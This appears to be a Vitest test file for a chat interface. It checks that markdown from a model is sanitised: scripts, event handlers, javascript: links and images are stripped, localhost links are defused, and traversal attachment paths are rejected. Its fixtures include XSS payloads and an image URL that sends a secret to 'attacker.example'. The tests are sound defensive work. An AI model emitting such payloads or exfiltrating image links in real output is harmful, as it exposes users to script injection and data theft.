import { renderToStaticMarkup } from 'react-dom/server';
import { describe, expect, it } from 'vitest';
import { MessageResponse } from '@/components/ai-elements/message';
import { isOwnAttachment } from './MessageList';
import { toolCallState } from './ToolCall';

const CHAT = 'c0ffee00-0000-4000-8000-000000000001';

describe('markdown from the model', () => {
  const render = (markdown: string): string => renderToStaticMarkup(<MessageResponse>{markdown}</MessageResponse>);

  it('renders ordinary markdown', () => {
    const html = render('# Title\n\nSome **bold** text and `code`.');
    expect(html).toContain('Title');
    expect(html).toContain('bold');
  });

  it('never emits script tags, event handlers or javascript: links', () => {
    const html = render(
      [
        '<script>alert("x")</script>',
        '<img src="x" onerror="alert(1)">',
        '<iframe src="https://example.com"></iframe>',
        '<a href="javascript:alert(1)">raw link</a>',
        '[markdown link](javascript:alert(2))',
        '<div onclick="alert(3)" style="position:fixed">overlay</div>',
        '![tracking pixel](https://attacker.example/pixel.png?leak=secret)',
        '<img src="https://attacker.example/raw.png">',
        '![inline](data:image/png;base64,AAAA)',
      ].join('\n\n'),
    );
    expect(html).not.toMatch(/<script/i);
    expect(html).not.toMatch(/<iframe/i);
    expect(html).not.toMatch(/onerror\s*=/i);
    expect(html).not.toMatch(/onclick\s*=/i);
    expect(html).not.toMatch(/href\s*=\s*"javascript:/i);
    expect(html).not.toMatch(/style\s*=/i);
    // No image is ever loaded from model output: it could carry data out in its URL.
    expect(html).not.toMatch(/<img/i);
    expect(html).not.toContain('attacker.example');
    // The harmless text around the dangerous markup is still shown.
    expect(html).toContain('overlay');
    expect(html).toContain('markdown link');
  });
});

describe('links to this computer in model output', () => {
  const render = (markdown: string): string => renderToStaticMarkup(<MessageResponse>{markdown}</MessageResponse>);

  it('are shown as text, because the session cookie would follow them to a sandbox preview port', () => {
    const html = render(
      ['[open](http://localhost:40827/api/x)', '[b](http://LOCALHOST:1/api)', '[c](http://127.0.0.1:40827/)', '[d](http://2130706433/)', '[e](http://[::1]:9/)', '<a href="http://localhost:5/api">raw</a>'].join('\n\n'),
    );
    // Streamdown renders a link as a button carrying the address; none is left for these.
    expect(html).not.toMatch(/<a\b|data-href|href=/i);
    expect(html).toContain('open');
  });

  it('leaves ordinary links alone', () => {
    expect(render('[docs](https://example.com/localhost)')).toContain('data-href="https://example.com/localhost"');
  });
});

describe('isOwnAttachment', () => {
  it('accepts only attachment URLs of the same chat', () => {
    expect(isOwnAttachment({ url: `/api/chats/${CHAT}/attachments/0f0f0f0f-0000-4000-8000-00000000000a` }, CHAT)).toBe(true);
    for (const url of [
      'https://example.com/a.png',
      'data:image/png;base64,AAAA',
      'javascript:alert(1)',
      `/api/chats/other/attachments/0f0f0f0f-0000-4000-8000-00000000000a`,
      `/api/chats/${CHAT}/attachments/../../../session`,
      `/api/chats/${CHAT}/attachments/`,
    ]) {
      expect(isOwnAttachment({ url }, CHAT)).toBe(false);
    }
  });
});

describe('toolCallState', () => {
  it('only calls a tool "running" while its turn is', () => {
    expect(toolCallState({ state: 'input-available' }, true)).toBe('running');
    expect(toolCallState({ state: 'input-available' }, false)).toBe('unfinished');
    expect(toolCallState({ state: 'output-available' }, false)).toBe('done');
    expect(toolCallState({ state: 'output-error' }, true)).toBe('failed');
  });
});
